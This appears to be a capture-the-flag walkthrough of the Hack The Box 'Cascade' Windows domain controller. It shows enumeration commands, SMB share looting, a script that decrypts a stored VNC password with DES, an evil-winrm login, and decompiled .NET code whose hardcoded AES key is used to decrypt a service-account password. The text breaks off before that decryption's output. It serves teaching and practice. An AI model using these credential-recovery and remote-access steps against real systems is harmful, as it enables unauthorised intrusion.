# HTB Cascade — Walkthrough

> **Difficulty:** Medium · **OS:** Windows 

Cascade is an Active Directory box that starts from an anonymous LDAP read and
ends at Domain Admin. The path runs through SMB shares, a DES-encrypted VNC
password, a reverse-engineered .NET auditing tool, and finally an old password
left behind on a deleted AD account.

**Attack path:** anon LDAP → `r.thompson` → SMB `Data` share → VNC password (DES)
→ `s.smith` → `Audit$` share → reversing `CascAudit.exe` (AES) → `ArkSvc` →
AD Recycle Bin → `TempAdmin` legacy password → `Administrator`.

---

## Enumeration

```bash
[raiden@arch Cascade]$ sudo nmap 10.129.74.130 -sCV --min-rate 1000 -oN ini-scan
Starting Nmap 7.993 ( https://nmap.org ) at 2026-11-26 23:16 +0530
Nmap scan report for 10.129.74.130
Host is up (0.15s latency).
Not shown: 985 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|   NSID:  ()
|   bind.version: 
|_    Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-26 17:45:17Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cascade.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cascade.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
49165/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: CASC-DC1; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-26T17:46:08
|_  start_date: 2026-11-26T17:33:58
| smb2-security-mode: 
|   2.1: 
|_    Message signing enabled and required
|_clock-skew: -1m47s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 85.03 seconds
```

```bash
[raiden@arch Cascade]$ nxc smb 10.129.74.130 -u '' -p ''
SMB         10.129.74.130   445    CASC-DC1         [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:CASC-DC1) (domain:cascade.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.74.130   445    CASC-DC1         [+] cascade.local\: 
[raiden@arch Cascade]$ nxc smb 10.129.74.130 -u '' -p '' --shares
SMB         10.129.74.130   445    CASC-DC1         [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:CASC-DC1) (domain:cascade.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.74.130   445    CASC-DC1         [+] cascade.local\: 
SMB         10.129.74.130   445    CASC-DC1         [-] Error enumerating shares: STATUS_ACCESS_DENIED
```
## Foothold: r.thompson

![[Screenshot_20261126_233533.png]]
```bash
[raiden@arch ai]$ echo "clk0bjVldmE=" | base64 -d
rY4n5eva
```
```bash
[raiden@arch tools]$ nxc smb 10.129.74.130 -u r.thompson -p rY4n5eva
SMB         10.129.74.130   445    CASC-DC1         [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:CASC-DC1) (domain:cascade.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.74.130   445    CASC-DC1         [+] cascade.local\r.thompson:rY4n5eva 
[raiden@arch tools]$ 
```
```bash
[raiden@arch tools]$ nxc smb 10.129.74.130 -u r.thompson -p rY4n5eva --shares
SMB         10.129.74.130   445    CASC-DC1         [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:CASC-DC1) (domain:cascade.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.74.130   445    CASC-DC1         [+] cascade.local\r.thompson:rY4n5eva 
SMB         10.129.74.130   445    CASC-DC1         [*] Enumerated shares
SMB         10.129.74.130   445    CASC-DC1         Share           Permissions            Remark
SMB         10.129.74.130   445    CASC-DC1         -----           -----------            ------
SMB         10.129.74.130   445    CASC-DC1         ADMIN$                                 Remote Admin
SMB         10.129.74.130   445    CASC-DC1         Audit$                                 
SMB         10.129.74.130   445    CASC-DC1         C$                                     Default share
SMB         10.129.74.130   445    CASC-DC1         Data            READ                   
SMB         10.129.74.130   445    CASC-DC1         IPC$                                   Remote IPC
SMB         10.129.74.130   445    CASC-DC1         NETLOGON        READ                   Logon server share 
SMB         10.129.74.130   445    CASC-DC1         print$          READ                   Printer Drivers
SMB         10.129.74.130   445    CASC-DC1         SYSVOL          READ                   Logon server share
```
## The Data share

```bash
[raiden@arch Cascade]$ smbclient \\\\10.129.74.130\\Data -U r.thompson%rY4n5eva
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Jan 27 08:57:34 2020
  ..                                  D        0  Mon Jan 27 08:57:34 2020
  Contractors                         D        0  Mon Jan 13 07:15:11 2020
  Finance                             D        0  Mon Jan 13 07:15:06 2020
  IT                                  D        0  Tue Jan 28 23:34:51 2020
  Production                          D        0  Mon Jan 13 07:15:18 2020
  Temps                               D        0  Mon Jan 13 07:15:15 2020

		6553343 blocks of size 4096. 1625124 blocks available
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
NT_STATUS_ACCESS_DENIED listing \Contractors\*
NT_STATUS_ACCESS_DENIED listing \Finance\*
NT_STATUS_ACCESS_DENIED listing \Production\*
NT_STATUS_ACCESS_DENIED listing \Temps\*
getting file \IT\Email Archives\Meeting_Notes_June_2018.html of size 2522 as IT/Email Archives/Meeting_Notes_June_2018.html (4.1 KiloBytes/sec) (average 4.1 KiloBytes/sec)
getting file \IT\Logs\Ark AD Recycle Bin\ArkAdRecycleBin.log of size 1303 as IT/Logs/Ark AD Recycle Bin/ArkAdRecycleBin.log (2.1 KiloBytes/sec) (average 3.1 KiloBytes/sec)
getting file \IT\Logs\DCs\dcdiag.log of size 5967 as IT/Logs/DCs/dcdiag.log (9.7 KiloBytes/sec) (average 5.3 KiloBytes/sec)
getting file \IT\Temp\s.smith\VNC Install.reg of size 2680 as IT/Temp/s.smith/VNC Install.reg (4.4 KiloBytes/sec) (average 5.1 KiloBytes/sec)
```
## Cracking the VNC password (DES)

![[Screenshot_20261127_064542.png]]![[Screenshot_20261127_064719.png]]![[Screenshot_20261127_065208.png]]
```python
from Crypto.Cipher import DES

ct  = bytes.fromhex("6bcf2a4b6e5aca0f")
key = bytes([0x17,0x52,0x6b,0x06,0x23,0x4e,0x58,0x07])

def revbits(b):
    r = 0
    for i in range(8):
        if b & (1 << i):
            r |= 1 << (7 - i)
    return r

key = bytes(revbits(b) for b in key)
print(DES.new(key, DES.MODE_ECB).decrypt(ct))   
```
That "Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f line isn't plaintext hex. TightVNC (like classic VNC) stores the password DES-encrypted with a hardcoded, publicly known key. So decoding the hex bytes alone gives garbage — you have to run them through DES.

How to decrypt it

The fixed VNC key is 17 52 6b 06 23 4e 58 07, but VNC reverses the bit order of each key byte before using it. Then DES-ECB decrypt the 8 ciphertext bytes

 b'sT333ve2'

![[Screenshot_20261127_065601.png]]
member of remote management users

## Shell as s.smith

```bash
evil-winrm -i 10.129.74.130 -u s.smith -p sT333ve2
```

```bash
*Evil-WinRM* PS C:\Users\s.smith\Documents> type ..\Desktop\user.txt
b7d0ac07**********
```
![[Screenshot_20261127_065939.png]]
member of audit share

```bash
*Evil-WinRM* PS C:\Users\s.smith\Documents> net user s.smith
User name                    s.smith
Full Name                    Steve Smith
Comment
User's comment
Country code                 000 (System Default)
Account active               Yes
Account expires              Never

Password last set            1/28/2020 7:58:05 PM
Password expires             Never
Password changeable          1/28/2020 7:58:05 PM
Password required            Yes
User may change password     No

Workstations allowed         All
Logon script                 MapAuditDrive.vbs
User profile
Home directory
Last logon                   1/28/2020 11:26:39 PM

Logon hours allowed          All

Local Group Memberships      *Audit Share          *IT
                             *Remote Management Use
Global Group memberships     *Domain Users
The command completed successfully.
```
have access to audit share![[Screenshot_20261127_071002.png]]![[Screenshot_20261127_071027.png]]
The MapDataDrive.vbs script mounts the Data drive that we previously accessed as r.thompson , while the MapAuditDrive.vbs script maps a previously inaccessible drive called Audit$
## The Audit$ share

```bash
[raiden@arch Audit$]$ smbclient \\\\10.129.74.130\\Audit$ -U s.smith%sT333ve2
Try "help" to get a list of possible commands.
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
getting file \CascAudit.exe of size 13312 as CascAudit.exe (15.5 KiloBytes/sec) (average 15.5 KiloBytes/sec)
getting file \CascCrypto.dll of size 12288 as CascCrypto.dll (20.4 KiloBytes/sec) (average 17.5 KiloBytes/sec)
getting file \RunAudit.bat of size 45 as RunAudit.bat (0.1 KiloBytes/sec) (average 13.1 KiloBytes/sec)
getting file \System.Data.SQLite.dll of size 363520 as System.Data.SQLite.dll (384.2 KiloBytes/sec) (average 133.8 KiloBytes/sec)
getting file \System.Data.SQLite.EF6.dll of size 186880 as System.Data.SQLite.EF6.dll (112.3 KiloBytes/sec) (average 126.0 KiloBytes/sec)
getting file \DB\Audit.db of size 24576 as DB/Audit.db (29.7 KiloBytes/sec) (average 111.2 KiloBytes/sec)
getting file \x64\SQLite.Interop.dll of size 1639936 as x64/SQLite.Interop.dll (643.2 KiloBytes/sec) (average 281.8 KiloBytes/sec)
getting file \x86\SQLite.Interop.dll of size 1246720 as x86/SQLite.Interop.dll (417.1 KiloBytes/sec) (average 318.8 KiloBytes/sec)
```
![[Screenshot_20261127_071343.png]]
```bash
[raiden@arch DB]$ file Audit.db 
Audit.db: SQLite 3.x database, last written using SQLite version 3027002, file counter 60, database pages 6, 1st free page 6, free pages 1, cookie 0x4b, schema 4, UTF-8, version-valid-for 60
```
it is a sqlite database
```bash
[raiden@arch DB]$ sqlite3 Audit.db 
SQLite version 3.54.1 2026-10-16 14:45:20
Enter ".help" for usage hints.
```
![[Screenshot_20261127_071606.png]]
```bash
[raiden@arch Cascade]$ echo "BQO515Kj9MdErXx6Q6AGOw==" | base64 -d
�ג���D�|zC�;
```
not readable

check the `CascAudit.exe` file

```bash
[raiden@arch Audit$]$ file CascAudit.exe 
CascAudit.exe: PE32 executable for MS Windows 4.00 (console), Intel i386 Mono/.Net assembly, 3 sections
```
## Reversing CascAudit.exe

decombiling the binary
```bash
[raiden@arch Audit$]$ ilspycmd CascAudit.exe
```
```
using System;
using System.CodeDom.Compiler;
using System.ComponentModel;
using System.ComponentModel.Design;
using System.Configuration;
using System.Data.SQLite;
using System.Diagnostics;
using System.DirectoryServices;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Resources;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Runtime.Versioning;
using System.Xml.Serialization;
using CascAudiot.My;
using CascCrypto;
using Microsoft.VisualBasic;
using Microsoft.VisualBasic.ApplicationServices;
using Microsoft.VisualBasic.CompilerServices;
using Microsoft.VisualBasic.Devices;

[assembly: CompilationRelaxations(8)]
[assembly: RuntimeCompatibility(WrapNonExceptionThrows = true)]
[assembly: Debuggable(DebuggableAttribute.DebuggingModes.IgnoreSymbolStoreSequencePoints)]
[assembly: AssemblyTitle("CascDbConnect")]
[assembly: AssemblyDescription("")]
[assembly: AssemblyCompany("")]
[assembly: AssemblyProduct("CascDbConnect")]
[assembly: AssemblyCopyright("Copyright ©  2020")]
[assembly: AssemblyTrademark("")]
[assembly: ComVisible(false)]
[assembly: Guid("36c207bd-4764-4455-bd77-21182dd14c12")]
[assembly: AssemblyFileVersion("1.0.0.0")]
[assembly: TargetFramework(".NETFramework,Version=v4.0", FrameworkDisplayName = ".NET Framework 4")]
[assembly: AssemblyVersion("1.0.0.0")]
namespace CascAudiot.My
{
	[GeneratedCode("MyTemplate", "11.0.0.0")]
	[EditorBrowsable(EditorBrowsableState.Never)]
	internal class MyApplication : ConsoleApplicationBase
	{
	}
	[GeneratedCode("MyTemplate", "11.0.0.0")]
	[EditorBrowsable(EditorBrowsableState.Never)]
	internal class MyComputer : Computer
	{
		[DebuggerHidden]
		[EditorBrowsable(EditorBrowsableState.Never)]
		public MyComputer()
		{
		}
	}
	[StandardModule]
	[HideModuleName]
	[GeneratedCode("MyTemplate", "11.0.0.0")]
	internal sealed class MyProject
	{
		[EditorBrowsable(EditorBrowsableState.Never)]
		[MyGroupCollection("System.Web.Services.Protocols.SoapHttpClientProtocol", "Create__Instance__", "Dispose__Instance__", "")]
		internal sealed class MyWebServices
		{
			[EditorBrowsable(EditorBrowsableState.Never)]
			[DebuggerHidden]
			public override bool Equals(object o)
			{
				return base.Equals(RuntimeHelpers.GetObjectValue(o));
			}

			[EditorBrowsable(EditorBrowsableState.Never)]
			[DebuggerHidden]
			public override int GetHashCode()
			{
				return base.GetHashCode();
			}

			[EditorBrowsable(EditorBrowsableState.Never)]
			[DebuggerHidden]
			internal new Type GetType()
			{
				return typeof(MyWebServices);
			}

			[EditorBrowsable(EditorBrowsableState.Never)]
			[DebuggerHidden]
			public override string ToString()
			{
				return base.ToString();
			}

			[DebuggerHidden]
			private static T Create__Instance__<T>(T instance) where T : new()
			{
				if (instance == null)
				{
					return new T();
				}
				return instance;
			}

			[DebuggerHidden]
			private void Dispose__Instance__<T>(ref T instance)
			{
				instance = default;
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public MyWebServices()
			{
			}
		}

		[EditorBrowsable(EditorBrowsableState.Never)]
		[ComVisible(false)]
		internal sealed class ThreadSafeObjectProvider<T> where T : new()
		{
			[CompilerGenerated]
			[ThreadStatic]
			private static T m_ThreadStaticValue;

			internal T GetInstance
			{
				[DebuggerHidden]
				get
				{
					if (m_ThreadStaticValue == null)
					{
						m_ThreadStaticValue = new T();
					}
					return m_ThreadStaticValue;
				}
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public ThreadSafeObjectProvider()
			{
			}
		}

		private static readonly ThreadSafeObjectProvider<MyComputer> m_ComputerObjectProvider = new ThreadSafeObjectProvider<MyComputer>();

		private static readonly ThreadSafeObjectProvider<MyApplication> m_AppObjectProvider = new ThreadSafeObjectProvider<MyApplication>();

		private static readonly ThreadSafeObjectProvider<User> m_UserObjectProvider = new ThreadSafeObjectProvider<User>();

		private static readonly ThreadSafeObjectProvider<MyWebServices> m_MyWebServicesObjectProvider = new ThreadSafeObjectProvider<MyWebServices>();

		[HelpKeyword("My.Computer")]
		internal static MyComputer Computer
		{
			[DebuggerHidden]
			get
			{
				return m_ComputerObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.Application")]
		internal static MyApplication Application
		{
			[DebuggerHidden]
			get
			{
				return m_AppObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.User")]
		internal static User User
		{
			[DebuggerHidden]
			get
			{
				return m_UserObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.WebServices")]
		internal static MyWebServices WebServices
		{
			[DebuggerHidden]
			get
			{
				return m_MyWebServicesObjectProvider.GetInstance;
			}
		}
	}
}
namespace CascAudiot.My.Resources
{
	[StandardModule]
	[GeneratedCode("System.Resources.Tools.StronglyTypedResourceBuilder", "16.0.0.0")]
	[DebuggerNonUserCode]
	[CompilerGenerated]
	[HideModuleName]
	internal sealed class Resources
	{
		private static ResourceManager resourceMan;

		private static CultureInfo resourceCulture;

		[EditorBrowsable(EditorBrowsableState.Advanced)]
		internal static ResourceManager ResourceManager
		{
			get
			{
				if (object.ReferenceEquals(resourceMan, null))
				{
					resourceMan = new ResourceManager("CascAudiot.Resources", typeof(Resources).Assembly);
				}
				return resourceMan;
			}
		}

		[EditorBrowsable(EditorBrowsableState.Advanced)]
		internal static CultureInfo Culture
		{
			get
			{
				return resourceCulture;
			}
			set
			{
				resourceCulture = value;
			}
		}
	}
}
namespace CascAudiot.My
{
	[CompilerGenerated]
	[GeneratedCode("Microsoft.VisualStudio.Editors.SettingsDesigner.SettingsSingleFileGenerator", "16.4.0.0")]
	[EditorBrowsable(EditorBrowsableState.Advanced)]
	internal sealed class MySettings : ApplicationSettingsBase
	{
		private static MySettings defaultInstance = (MySettings)(object)SettingsBase.Synchronized((SettingsBase)(object)new MySettings());

		public static MySettings Default => defaultInstance;
	}
	[StandardModule]
	[HideModuleName]
	[DebuggerNonUserCode]
	[CompilerGenerated]
	internal sealed class MySettingsProperty
	{
		[HelpKeyword("My.Settings")]
		internal static MySettings Settings => MySettings.Default;
	}
}
namespace CascAudiot
{
	[StandardModule]
	internal sealed class MainModule
	{
		private const int USER_DISABLED = 2;

		[STAThread]
		public static void Main()
		{
			//IL_0135: Unknown result type (might be due to invalid IL or missing references)
			//IL_013c: Expected Obj, but got Unknown
			//IL_0161: Unknown result type (might be due to invalid IL or missing references)
			//IL_0168: Expected Obj, but got Unknown
			//IL_01f6: Unknown result type (might be due to invalid IL or missing references)
			//IL_01fd: Expected Obj, but got Unknown
			if (((ConsoleApplicationBase)MyProject.Application).CommandLineArgs.Count != 1)
			{
				Console.WriteLine("Invalid number of command line args specified. Must specify database path only");
				return;
			}
			using SQLiteConnection sQLiteConnection = new SQLiteConnection("Data Source=" + ((ConsoleApplicationBase)MyProject.Application).CommandLineArgs[0] + ";Version=3;");
			string text = string.Empty;
			string password = string.Empty;
			string text2 = string.Empty;
			try
			{
				sQLiteConnection.Open();
				SQLiteCommand sQLiteCommand = new SQLiteCommand("SELECT * FROM LDAP", sQLiteConnection);
				try
				{
					SQLiteDataReader sQLiteDataReader = sQLiteCommand.ExecuteReader();
					try
					{
						sQLiteDataReader.Read();
						text = Conversions.ToString(sQLiteDataReader["Uname"]);
						text2 = Conversions.ToString(sQLiteDataReader["Domain"]);
						string encryptedString = Conversions.ToString(sQLiteDataReader["Pwd"]);
						try
						{
							password = Crypto.DecryptString(encryptedString, "c4scadek3y654321");
						}
						catch (Exception ex)
						{
							ProjectData.SetProjectError(ex);
							Exception ex2 = ex;
							Console.WriteLine("Error decrypting password: " + ex2.Message);
							ProjectData.ClearProjectError();
							return;
						}
					}
					finally
					{
						IDisposable disposable = sQLiteDataReader as IDisposable;
						if (disposable != null)
						{
							disposable.Dispose();
						}
					}
				}
				finally
				{
					((IDisposable)(object)sQLiteCommand)?.Dispose();
				}
				sQLiteConnection.Close();
			}
			catch (Exception ex3)
			{
				ProjectData.SetProjectError(ex3);
				Exception ex4 = ex3;
				Console.WriteLine("Error getting LDAP connection data From database: " + ex4.Message);
				ProjectData.ClearProjectError();
				return;
			}
			int num = 0;
			DirectoryEntry val = new DirectoryEntry();
			try
			{
				val.Username = text2 + "\\" + text;
				val.Password = password;
				val.AuthenticationType = (AuthenticationTypes)1;
				DirectorySearcher val2 = new DirectorySearcher(val);
				try
				{
					val2.Tombstone = true;
					val2.PageSize = 1000;
					val2.Filter = "(&(isDeleted=TRUE)(objectclass=user))";
					val2.PropertiesToLoad.AddRange(new string[3] { "cn", "sAMAccountName", "distinguishedName" });
					SearchResultCollection val3 = val2.FindAll();
					try
					{
						Console.WriteLine("Found " + Conversions.ToString(val3.Count) + " results from LDAP query");
						sQLiteConnection.Open();
						try
						{
							foreach (SearchResult item in val3)
							{
								SearchResult val4 = item;
								string value = string.Empty;
								string value2 = string.Empty;
								string value3 = string.Empty;
								if (val4.Properties.Contains("cn"))
								{
									value = Conversions.ToString(val4.Properties["cn"][0]);
								}
								if (val4.Properties.Contains("sAMAccountName"))
								{
									value2 = Conversions.ToString(val4.Properties["sAMAccountName"][0]);
								}
								if (val4.Properties.Contains("distinguishedName"))
								{
									value3 = Conversions.ToString(val4.Properties["distinguishedName"][0]);
								}
								SQLiteCommand sQLiteCommand2 = new SQLiteCommand("INSERT INTO DeletedUserAudit (Name,Username,DistinguishedName) VALUES (@Name,@Username,@Dn)", sQLiteConnection);
								try
								{
									sQLiteCommand2.Parameters.AddWithValue("@Name", value);
									sQLiteCommand2.Parameters.AddWithValue("@Username", value2);
									sQLiteCommand2.Parameters.AddWithValue("@Dn", value3);
									num = checked(num + sQLiteCommand2.ExecuteNonQuery());
								}
								finally
								{
									((IDisposable)(object)sQLiteCommand2)?.Dispose();
								}
							}
						}
						finally
						{
							sQLiteConnection.Close();
							Console.WriteLine("Successfully inserted " + Conversions.ToString(num) + " row(s) into database");
						}
					}
					finally
					{
						((IDisposable)val3)?.Dispose();
					}
				}
				finally
				{
					((IDisposable)val2)?.Dispose();
				}
			}
			finally
			{
				((IDisposable)val)?.Dispose();
			}
		}
	}
	public class SettingsFile
	{
		public string RootLdapPath { get; set; }

		public string Username { get; set; }

		public string Password { get; set; }

		public SettingsFile()
		{
			RootLdapPath = string.Empty;
			Username = string.Empty;
			Password = string.Empty;
		}

		public void SaveToFile(string FilePath)
		{
			using FileStream stream = new FileStream(FilePath, FileMode.Create);
			new XmlSerializer(typeof(SettingsFile)).Serialize(stream, this);
		}

		public static SettingsFile LoadFromFile(string FilePath)
		{
			using FileStream stream = new FileStream(FilePath, FileMode.Open);
			return (SettingsFile)new XmlSerializer(typeof(SettingsFile)).Deserialize(stream);
		}
	}
}

```
The program opens the SQLite database, reads the password and decrypts it with the Crypto.DecryptString function, using the key c4scadek3y654321
```bash
[raiden@arch Audit$]$ ilspycmd CascCrypto.dll
```
```bash
using System;
using System.CodeDom.Compiler;
using System.ComponentModel;
using System.ComponentModel.Design;
using System.Configuration;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Resources;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Runtime.Versioning;
using System.Security.Cryptography;
using System.Text;
using Microsoft.VisualBasic;
using Microsoft.VisualBasic.ApplicationServices;
using Microsoft.VisualBasic.CompilerServices;
using Microsoft.VisualBasic.Devices;
using Microsoft.VisualBasic.MyServices.Internal;

[assembly: AssemblyProduct("AesCrypto")]
[assembly: AssemblyTitle("AesCrypto")]
[assembly: AssemblyCopyright("Copyright ©  2020")]
[assembly: CompilationRelaxations(8)]
[assembly: RuntimeCompatibility(WrapNonExceptionThrows = true)]
[assembly: AssemblyTrademark("")]
[assembly: AssemblyDescription("")]
[assembly: Debuggable(DebuggableAttribute.DebuggingModes.Default | DebuggableAttribute.DebuggingModes.IgnoreSymbolStoreSequencePoints)]
[assembly: AssemblyCompany("")]
[assembly: TargetFramework(".NETFramework,Version=v4.0", FrameworkDisplayName = ".NET Framework 4")]
[assembly: AssemblyFileVersion("1.0.0.0")]
[assembly: Guid("0966f92c-86bc-41f0-8347-aa34a5ec785d")]
[assembly: ComVisible(false)]
[assembly: AssemblyVersion("1.0.0.0")]
namespace CascCrypto.My
{
	[EditorBrowsable(EditorBrowsableState.Never)]
	[GeneratedCode("MyTemplate", "10.0.0.0")]
	internal class MyApplication : ApplicationBase
	{
	}
	[EditorBrowsable(EditorBrowsableState.Never)]
	[GeneratedCode("MyTemplate", "10.0.0.0")]
	internal class MyComputer : Computer
	{
		[DebuggerHidden]
		[EditorBrowsable(EditorBrowsableState.Never)]
		public MyComputer()
		{
		}
	}
	[GeneratedCode("MyTemplate", "10.0.0.0")]
	[HideModuleName]
	[StandardModule]
	internal sealed class MyProject
	{
		[MyGroupCollection("System.Web.Services.Protocols.SoapHttpClientProtocol", "Create__Instance__", "Dispose__Instance__", "")]
		[EditorBrowsable(EditorBrowsableState.Never)]
		internal sealed class MyWebServices
		{
			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public override bool Equals(object o)
			{
				return base.Equals(RuntimeHelpers.GetObjectValue(o));
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public override int GetHashCode()
			{
				return base.GetHashCode();
			}

			[EditorBrowsable(EditorBrowsableState.Never)]
			[DebuggerHidden]
			internal new Type GetType()
			{
				return typeof(MyWebServices);
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public override string ToString()
			{
				return base.ToString();
			}

			[DebuggerHidden]
			private static T Create__Instance__<T>(T instance) where T : new()
			{
				if (instance == null)
				{
					return new T();
				}
				return instance;
			}

			[DebuggerHidden]
			private void Dispose__Instance__<T>(ref T instance)
			{
				instance = default;
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public MyWebServices()
			{
			}
		}

		[ComVisible(false)]
		[EditorBrowsable(EditorBrowsableState.Never)]
		internal sealed class ThreadSafeObjectProvider<T> where T : new()
		{
			private readonly ContextValue<T> m_Context;

			internal T GetInstance
			{
				[DebuggerHidden]
				get
				{
					T val = m_Context.Value;
					if (val == null)
					{
						val = new T();
						m_Context.Value = val;
					}
					return val;
				}
			}

			[DebuggerHidden]
			[EditorBrowsable(EditorBrowsableState.Never)]
			public ThreadSafeObjectProvider()
			{
				m_Context = new ContextValue<T>();
			}
		}

		private static readonly ThreadSafeObjectProvider<MyComputer> m_ComputerObjectProvider = new ThreadSafeObjectProvider<MyComputer>();

		private static readonly ThreadSafeObjectProvider<MyApplication> m_AppObjectProvider = new ThreadSafeObjectProvider<MyApplication>();

		private static readonly ThreadSafeObjectProvider<User> m_UserObjectProvider = new ThreadSafeObjectProvider<User>();

		private static readonly ThreadSafeObjectProvider<MyWebServices> m_MyWebServicesObjectProvider = new ThreadSafeObjectProvider<MyWebServices>();

		[HelpKeyword("My.Computer")]
		internal static MyComputer Computer
		{
			[DebuggerHidden]
			get
			{
				return m_ComputerObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.Application")]
		internal static MyApplication Application
		{
			[DebuggerHidden]
			get
			{
				return m_AppObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.User")]
		internal static User User
		{
			[DebuggerHidden]
			get
			{
				return m_UserObjectProvider.GetInstance;
			}
		}

		[HelpKeyword("My.WebServices")]
		internal static MyWebServices WebServices
		{
			[DebuggerHidden]
			get
			{
				return m_MyWebServicesObjectProvider.GetInstance;
			}
		}
	}
}
namespace CascCrypto
{
	public class Crypto
	{
		public const string DefaultIV = "1tdyjCbY1Ix49842";

		public const int Keysize = 128;

		public static string EncryptString(string Plaintext, string Key)
		{
			byte[] bytes = Encoding.UTF8.GetBytes(Plaintext);
			Aes aes = Aes.Create();
			aes.BlockSize = 128;
			aes.KeySize = 128;
			aes.IV = Encoding.UTF8.GetBytes("1tdyjCbY1Ix49842");
			aes.Key = Encoding.UTF8.GetBytes(Key);
			aes.Mode = CipherMode.CBC;
			using MemoryStream memoryStream = new MemoryStream();
			using (CryptoStream cryptoStream = new CryptoStream(memoryStream, aes.CreateEncryptor(), CryptoStreamMode.Write))
			{
				cryptoStream.Write(bytes, 0, bytes.Length);
				cryptoStream.FlushFinalBlock();
			}
			return Convert.ToBase64String(memoryStream.ToArray());
		}

		public static string DecryptString(string EncryptedString, string Key)
		{
			byte[] array = Convert.FromBase64String(EncryptedString);
			Aes aes = Aes.Create();
			aes.KeySize = 128;
			aes.BlockSize = 128;
			aes.IV = Encoding.UTF8.GetBytes("1tdyjCbY1Ix49842");
			aes.Mode = CipherMode.CBC;
			aes.Key = Encoding.UTF8.GetBytes(Key);
			using MemoryStream stream = new MemoryStream(array);
			using CryptoStream cryptoStream = new CryptoStream(stream, aes.CreateDecryptor(), CryptoStreamMode.Read);
			byte[] array2 = new byte[checked(array.Length - 1 + 1)];
			cryptoStream.Read(array2, 0, array2.Length);
			return Encoding.UTF8.GetString(array2);
		}
	}
}
namespace CascCrypto.My.Resources
{
	[DebuggerNonUserCode]
	[HideModuleName]
	[GeneratedCode("System.Resources.Tools.StronglyTypedResourceBuilder", "4.0.0.0")]
	[StandardModule]
	[CompilerGenerated]
	internal sealed class Resources
	{
		private static ResourceManager resourceMan;

		private static CultureInfo resourceCulture;

		[EditorBrowsable(EditorBrowsableState.Advanced)]
		internal static ResourceManager ResourceManager
		{
			get
			{
				if (object.ReferenceEquals(resourceMan, null))
				{
					ResourceManager resourceManager = new ResourceManager("CascCrypto.Resources", typeof(Resources).Assembly);
					resourceMan = resourceManager;
				}
				return resourceMan;
			}
		}

		[EditorBrowsable(EditorBrowsableState.Advanced)]
		internal static CultureInfo Culture
		{
			get
			{
				return resourceCulture;
			}
			set
			{
				resourceCulture = value;
			}
		}
	}
}
namespace CascCrypto.My
{
	[GeneratedCode("Microsoft.VisualStudio.Editors.SettingsDesigner.SettingsSingleFileGenerator", "10.0.0.0")]
	[EditorBrowsable(EditorBrowsableState.Advanced)]
	[CompilerGenerated]
	internal sealed class MySettings : ApplicationSettingsBase
	{
		private static MySettings defaultInstance = (MySettings)(object)SettingsBase.Synchronized((SettingsBase)(object)new MySettings());

		public static MySettings Default => defaultInstance;
	}
	[CompilerGenerated]
	[HideModuleName]
	[StandardModule]
	[DebuggerNonUserCode]
	internal sealed class MySettingsProperty
	{
		[HelpKeyword("My.Settings")]
		internal static MySettings Settings => MySettings.Default;
	}
}

```
A 128-bit AES algorithm is used to decrypt the password. The encryption mode is set to 1 and the IV is set to 1tdyjCbY1Ix49842 . According to the .NET documentation, mode 1 corresponds to CBC. The pyaes module can be used to decrypt the password

## Decrypting the LDAP password (AES)

decrypting the password
```python
import pyaes
from base64 import b64decode
key = b"c4scadek3y654321"
iv = b"1tdyjCbY1Ix49842"
aes = pyaes.AESModeOfOperationCBC(key, iv = iv)
decrypted = aes.decrypt(b64decode('BQO5l5Kj9MdErXx6Q6AGOw=='))
print(decrypted.decode())
```
```bash
[raiden@arch Audit$]$ python3 decrypt.py 
